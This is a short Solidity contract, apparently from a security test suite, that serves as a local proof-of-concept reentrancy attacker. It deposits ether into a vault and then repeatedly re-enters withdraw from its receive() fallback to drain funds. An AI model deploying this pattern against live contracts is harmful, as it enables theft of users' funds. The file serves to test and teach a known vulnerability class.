// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IReentrancyVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

/// @notice Local proof-of-concept attacker for the vulnerable vault.
contract ReentrancyAttacker {
    IReentrancyVault private vault;
    uint256 private withdrawalAmount;
    uint256 private remainingReentries;

    function attack(IReentrancyVault target, uint256 amount, uint256 reentries) external payable {
        require(msg.value > 0, "zero attack deposit");
        vault = target;
        withdrawalAmount = amount;
        remainingReentries = reentries;

        vault.deposit{value: msg.value}();
        vault.withdraw(amount);
    }

    receive() external payable {
        if (remainingReentries == 0) return;

        remainingReentries -= 1;
        try vault.withdraw(withdrawalAmount) {} catch {}
    }
}